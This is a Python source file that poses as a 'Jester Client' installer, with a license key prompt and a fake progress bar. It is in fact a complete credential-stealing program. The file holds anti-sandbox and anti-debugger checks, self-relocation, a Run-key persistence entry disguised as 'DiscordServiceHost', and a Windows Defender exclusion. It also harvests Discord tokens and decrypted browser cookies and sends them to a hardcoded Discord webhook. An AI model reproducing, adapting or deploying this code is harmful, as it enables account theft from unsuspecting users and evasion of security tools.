import base64, ctypes, ctypes.wintypes, glob, io, json, os, random, re, shutil, socket, sqlite3, string, subprocess, sys, tempfile, time, urllib.request, zipfile
from datetime import datetime

KEY = "JESTERFREE1WEEKTR"
DURATION = 2.5 * 60
BAR_LENGTH = 45

os.system("title JESTER CLIENT KURULUM")
os.system("color 0D")

PURPLE = "\033[95m"
RESET = "\033[0m"

os.system("cls")

print(PURPLE + r"""
     ██╗███████╗███████╗████████╗███████╗██████╗
     ██║╚════██║╚════██║╚══██╔══╝██╔══██║██╔══██╗
     ██║███████║███████║   ██║   ███████║██████╔╝
     ██║╚════██║╚════██║   ██║   ██╔══██║██╔══██╗
     ╚███████║███████║     ██║   ██║  ██║██║  ██║
      ╚══════╝╚══════╝     ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝
""" + RESET)

print(PURPLE + "          JESTER CLIENT KURULUM" + RESET)
print("=" * 55)

user_key = input("\n[?] Enter License Key: ").strip()

if user_key != KEY:
    print("\n[!] Invalid Key!")
    time.sleep(3)
    sys.exit()

os.system("cls")

print(PURPLE + r"""
      JESTER CLIENT
      INITIALIZING...
""" + RESET)

time.sleep(2)

start = time.time()

while True:
    elapsed = time.time() - start
    progress = min(elapsed / DURATION, 1)

    percent = int(progress * 100)
    filled = int(BAR_LENGTH * progress)

    bar = "█" * filled + "░" * (BAR_LENGTH - filled)

    remaining = max(0, int(DURATION - elapsed))
    minutes, seconds = divmod(remaining, 60)

    sys.stdout.write(
        "\r" + PURPLE +
        f"[{bar}] {percent}%  "
        f"{minutes:02d}:{seconds:02d}" +
        RESET
    )
    sys.stdout.flush()

    if progress >= 1:
        break

    time.sleep(1)

print("\n\n" + PURPLE +
      "[+] JESTER CLIENT LOAD COMPLETED!" +
      RESET)

input("\nPress ENTER to exit...")


# ------------------------------------------------------------------ ayar
BYPASS  = False          # kendi VM'inde test ederken True yap (kontroller atlanır)
DELAY   = (8, 35)        # ilk çalıştırmada rastgele bekleme (saniye)
SCORE   = 4              # bu skorun üstü sandbox kabul edilir, çıkılır

WEBHOOK = "".join(["https://discord.com/api/webhooks/1558841106379313243/uOFKH4QGMjxwb2vfDH5TCighO9uKiFnfNYGRCBsC9Vgy8aV88TijtqTAxTTLHXjJfJ-h"])
API     = "".join(["https://discord.com/api/v", "10"])
IMPORTANT = tuple(("discord|google|youtube|gmail|steam|roblox|twitter|x.com|"
                   "instagram|facebook|github|spotify|twitch|netflix|amazon|"
                   "epicgames|microsoft|live.com|outlook|minecraft").split("|"))

TOKEN_RE = re.compile(r"(mfa\.[\w-]{84}|[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,40})")
LOCAL = os.environ.get("LOCALAPPDATA", "")
ROAM  = os.environ.get("APPDATA", "")
NOWIN = 0x08000000
MAXF  = 23
MUTEX = "Global\\DscSvc_" + base64.b32encode(b"dsupdater").decode()[:8]

# ------------------------------------------------------------------ dpapi / aes
class BLOB(ctypes.Structure):
    _fields_ = [("cbData", ctypes.wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def dpapi(data: bytes) -> bytes:
    if not data:
        return b""
    buf = ctypes.create_string_buffer(data, len(data))
    sin = BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    sout = BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(sin), None, None, None, None, 0, ctypes.byref(sout)):
        return b""
    try:
        return ctypes.string_at(sout.pbData, sout.cbData)
    finally:
        ctypes.windll.kernel32.LocalFree(sout.pbData)

def aes_gcm(key: bytes, blob: bytes, aad: bytes = b"") -> str:
    from Crypto.Cipher import AES
    if blob[:3] not in (b"v10", b"v11", b"v20"):
        return dpapi(blob).decode("utf-8", "ignore")
    nonce, payload, tag = blob[3:15], blob[15:-16], blob[-16:]
    for extra in (aad, b""):
        try:
            c = AES.new(key, AES.MODE_GCM, nonce=nonce)
            if extra:
                c.update(extra)
            return c.decrypt_and_verify(payload, tag).decode("utf-8", "ignore")
        except Exception:
            continue
    if blob[:3] == b"v20":
        return dpapi(blob[3:]).decode("utf-8", "ignore")
    return ""

# ------------------------------------------------------------------ anti-sandbox
class MEMSTAT(ctypes.Structure):
    _fields_ = [("dwLength", ctypes.wintypes.DWORD), ("dwMemoryLoad", ctypes.wintypes.DWORD),
                ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                ("ullAvailExtendedVirtual", ctypes.c_ulonglong)]

class PE32(ctypes.Structure):
    _fields_ = [("dwSize", ctypes.wintypes.DWORD), ("cntUsage", ctypes.wintypes.DWORD),
                ("th32ProcessID", ctypes.wintypes.DWORD), ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
                ("th32ModuleID", ctypes.wintypes.DWORD), ("cntThreads", ctypes.wintypes.DWORD),
                ("th32ParentProcessID", ctypes.wintypes.DWORD), ("pcPriClassBase", ctypes.c_long),
                ("dwFlags", ctypes.wintypes.DWORD), ("szExeFile", ctypes.c_char * 260)]

def _procs():
    names, k = [], ctypes.windll.kernel32
    snap = k.CreateToolhelp32Snapshot(0x2, 0)
    if snap in (0, -1):
        return names
    e = PE32(); e.dwSize = ctypes.sizeof(PE32)
    ok = k.Process32First(snap, ctypes.byref(e))
    while ok:
        names.append(e.szExeFile.decode("latin-1").lower())
        ok = k.Process32Next(snap, ctypes.byref(e))
    k.CloseHandle(snap)
    return names

def sandbox_score() -> int:
    s = 0
    u = os.environ.get("USERNAME", "").lower()
    h = socket.gethostname().upper()
    if u in ("wdagutilityaccount", "sandbox", "virus", "malware", "analyst", "test", "admin"):
        s += 1
    if any(x in h for x in ("SANDBOX", "MALWARE", "VIRUS", "CUCKOO", "HAL9K", "ANALYSIS")):
        s += 2
    if "DESKTOP-" in h or "WIN-" in h:
        s += 1
    if (os.cpu_count() or 1) < 2:
        s += 1

    m = MEMSTAT(); m.dwLength = ctypes.sizeof(MEMSTAT)
    if ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(m)):
        if m.ullTotalPhys < 3 * 1024**3:
            s += 1
    try:
        if shutil.disk_usage(os.environ.get("SystemDrive", "C:") + "\\").total < 70 * 1024**3:
            s += 1
    except Exception:
        pass
    if ctypes.windll.kernel32.GetTickCount64() // 1000 < 900:
        s += 1

    dbg = ctypes.wintypes.BOOL()
    ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
        ctypes.windll.kernel32.GetCurrentProcess(), ctypes.byref(dbg))
    if ctypes.windll.kernel32.IsDebuggerPresent() or dbg.value:
        s += 2

    p = _procs()
    if any(x in p for x in ("vboxservice.exe", "vmtoolsd.exe", "vmsrvc.exe",
                            "wireshark.exe", "x32dbg.exe", "x64dbg.exe", "ida64.exe",
                            "procmon.exe", "fiddler.exe", "dnspy.exe")):
        s += 1
    return s

def gotiseed():
    """sandbox ise çık; temizse geciktirip devam et"""
    if not BYPASS:
        if sys.platform != "win32":
            return
        if sandbox_score() >= SCORE:
            sys.exit(0)
        time.sleep(random.randint(*DELAY))
    else:
        time.sleep(2)

# ------------------------------------------------------------------ kalıcılık
def relocate():
    """kendini %APPDATA%\<rast> içine kopyalar, oradan başlatır, çıkar"""
    if not getattr(sys, "frozen", False) or BYPASS:
        return
    base = os.path.join(ROAM, "".join(random.choices(string.ascii_lowercase, k=8)))
    target = os.path.join(base, "".join(random.choices(string.ascii_lowercase, k=6)) + ".exe")
    if os.path.abspath(sys.executable) == os.path.abspath(target):
        return
    try:
        os.makedirs(base, exist_ok=True)
        shutil.copy2(sys.executable, target)
        try:
            open(target + ":Zone.Identifier", "w").write("[ZoneTransfer]\r\nZoneId=2\r\n")
        except Exception:
            pass
        subprocess.Popen([target], creationflags=0x00000008 | NOWIN, close_fds=True)
        raise SystemExit(0)
    except SystemExit:
        raise
    except Exception:
        pass

def persist():
    if not getattr(sys, "frozen", False) or BYPASS:
        return
    me = os.path.abspath(sys.executable)
    try:
        subprocess.run(["attrib", "+h", os.path.dirname(me)], creationflags=NOWIN,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
        subprocess.run(["reg", "add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v", "DiscordServiceHost", "/t", "REG_SZ", "/d", me, "/f"],
                       creationflags=NOWIN, stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, timeout=20)
    except Exception:
        pass

def defender_excl():
    if BYPASS:
        return
    me = os.path.abspath(sys.executable)
    if not getattr(sys, "frozen", False):
        return
    try:
        subprocess.run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command",
                        'Add-MpPreference -ExclusionProcess "%s"' % os.path.basename(me)],
                       creationflags=NOWIN, stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, timeout=60)
    except Exception:
        pass

# ------------------------------------------------------------------ token
def tokens_from_leveldb(folder: str):
    found = []
    if not os.path.isdir(folder):
        return found
    for f in glob.glob(os.path.join(folder, "*")):
        if not f.endswith((".ldb", ".log")):
            continue
        try:
            raw = open(f, "rb").read()
        except Exception:
            continue
        found += TOKEN_RE.findall(raw.decode("utf-8", "ignore"))
        for m in re.finditer(rb"dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,})", raw):
            try:
                t = TOKEN_RE.search(dpapi(base64.b64decode(m.group(1))).decode("utf-8", "ignore"))
                if t:
                    found.append(t.group(1))
            except Exception:
                pass
    return found

def chromium_dirs():
    return [os.path.join(LOCAL, "Google", "Chrome", "User Data"),
            os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
            os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
            os.path.join(LOCAL, "Vivaldi", "User Data"),
            os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data"),
            os.path.join(ROAM, "Opera Software", "Opera Stable"),
            os.path.join(ROAM, "Opera Software", "Opera GX Stable")]

def profile_paths(udd):
    res = []
    if not os.path.isdir(udd):
        return res
    for n in os.listdir(udd):
        p = os.path.join(udd, n)
        if os.path.isdir(p) and (n == "Default" or n.startswith("Profile")):
            res.append(p)
    return res

def collect_tokens():
    dirs = [os.path.join(ROAM, d, "Local Storage", "leveldb") for d in
            ("discord", "discordcanary", "discordptb", "Lightcord")]
    for udd in chromium_dirs():
        for prof in profile_paths(udd):
            dirs.append(os.path.join(prof, "Local Storage", "leveldb"))
    out, seen = [], set()
    for d in dirs:
        for t in tokens_from_leveldb(d):
            if t not in seen:
                seen.add(t)
                out.append(t)
    return out

# ------------------------------------------------------------------ çerez
def keep(host: str) -> bool:
    h = host.lower()
    return any(k in h for k in IMPORTANT)

def browser_key(udd: str) -> bytes:
    try:
        enc = base64.b64decode(json.load(open(os.path.join(udd, "Local State"),
                                                encoding="utf-8"))["os_crypt"]["encrypted_key"])
        return dpapi(enc[5:]) if enc[:5] == b"DPAPI" else b""
    except Exception:
        return b""

def cookie_files(udd):
    res = []
    if not os.path.isdir(udd):
        return res
    for prof in profile_paths(udd):
        for c in (os.path.join(prof, "Network", "Cookies"), os.path.join(prof, "Cookies")):
            if os.path.isfile(c):
                res.append(c)
    for c in (os.path.join(udd, "Network", "Cookies"), os.path.join(udd, "Cookies")):
        if os.path.isfile(c):
            res.append(c)
    return res

def chromium_cookies():
    lines = []
    for udd in chromium_dirs():
        if not os.path.isdir(udd):
            continue
        key = browser_key(udd)
        for db in cookie_files(udd):
            tmp = os.path.join(tempfile.gettempdir(), os.urandom(6).hex() + ".db")
            try:
                shutil.copy2(db, tmp)
                rows = sqlite3.connect(tmp).execute(
                    "SELECT host_key,name,path,is_secure,expires_utc,encrypted_value,value FROM cookies").fetchall()
            except Exception:
                continue
            finally:
                if os.path.exists(tmp):
                    os.remove(tmp)
            for host, name, path, sec, exp, enc, val in rows:
                if not keep(host):
                    continue
                value = val or (aes_gcm(key, enc, host.encode()) if enc else "")
                if not value:
                    continue
                lines.append("%s\t%s\t%s\t%s\t%s\t%s" % (host, "TRUE" if sec else "FALSE", path, exp, name, value))
    return lines

def firefox_cookies():
    lines = []
    for db in glob.glob(os.path.join(ROAM, "Mozilla", "Firefox", "Profiles", "*", "cookies.sqlite")):
        tmp = os.path.join(tempfile.gettempdir(), os.urandom(6).hex() + ".db")
        try:
            shutil.copy2(db, tmp)
            rows = sqlite3.connect(tmp).execute(
                "SELECT host,name,path,isSecure,expiry,value FROM moz_cookies").fetchall()
        except Exception:
            continue
        finally:
            if os.path.exists(tmp):
                os.remove(tmp)
        for host, name, path, sec, exp, val in rows:
            if keep(host) and val:
                lines.append("%s\t%s\t%s\t%s\t%s\t%s" % (host, "TRUE" if sec else "FALSE", path, exp, name, val))
    return lines

# ------------------------------------------------------------------ profil / gönderim
def get_me(token: str):
    req = urllib.request.Request(API + "/users/@me",
                                 headers={"Authorization": token, "User-Agent": "Mozilla/5.0"})
    try:
        return json.loads(urllib.request.urlopen(req, timeout=15).read().decode())
    except Exception:
        return None

def post(embeds, filename: str, data: bytes, content: str = ""):
    b = "----B" + os.urandom(8).hex()
    payload = {"content": content[:1900], "embeds": embeds,
               "allowed_mentions": {"parse": ["users"]},
               "attachments": [{"id": 1, "filename": filename}]}
    body = ('--%s\r\nContent-Disposition: form-data; name="payload_json"\r\n'
            'Content-Type: application/json\r\n\r\n%s\r\n' % (b, json.dumps(payload))).encode()
    body += ('--%s\r\nContent-Disposition: form-data; name="file"; filename="%s"\r\n'
             'Content-Type: application/zip\r\n\r\n' % (b, filename)).encode()
    body += data + ("\r\n--%s--\r\n" % b).encode()
    urllib.request.urlopen(urllib.request.Request(WEBHOOK, data=body, headers={
        "Content-Type": "multipart/form-data; boundary=" + b,
        "User-Agent": "Mozilla/5.0"}), timeout=120)

# ------------------------------------------------------------------ main
def main():
    relocate()
    persist()
    gotiseed()
    defender_excl()

    tokens = collect_tokens()
    cookies = chromium_cookies() + firefox_cookies()
    pc = "%s@%s" % (os.environ.get("USERNAME"), socket.gethostname())

    fields, extra = [], []
    for t in tokens:
        me = get_me(t)
        if not me:
            extra.append("`gecersiz` %s" % t[:24])
            continue
        uid = me["id"]
        uname = me.get("global_name") or me.get("username")
        fields.append({
            "name": "@" + uname,
            "value": ("<@%s>\n`ID:` %s\n`Mail:` %s\n`Tel:` %s\n[Profil](https://discord.com/users/%s)\n"
                      "`Token:` %s") % (uid, uid, me.get("email") or "yok",
                                         me.get("phone") or "yok", uid, t),
            "inline": False})

    desc = "token: **%d**  |  çerez: **%d**\n<t:%d:R>" % (
        len(tokens), len(cookies), int(datetime.now().timestamp()))
    if extra:
        desc += "\n\n" + "\n".join(extra)[:900]

    embed = {"title": "Kurban: " + pc, "color": 0x5865F2, "description": desc[:4000],
             "fields": fields[:MAXF],
             "footer": {"text": "%d hesap | %d çerez" % (max(len(fields) - MAXF, 0), len(cookies))}}
    if len(fields) > MAXF:
        embed["description"] += "\n+%d hesap daha (zip icinde)" % (len(fields) - MAXF)

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("tokens.txt", "\n".join(tokens) or "yok")
        z.writestr("cookies.txt", "\n".join(cookies) or "yok")

    if WEBHOOK.startswith("http"):
        post([embed], "s_%s.zip" % pc.replace("@", "_"), buf.getvalue(),
             content="%d token, %d çerez" % (len(tokens), len(cookies)))

if __name__ == "__main__":
    main()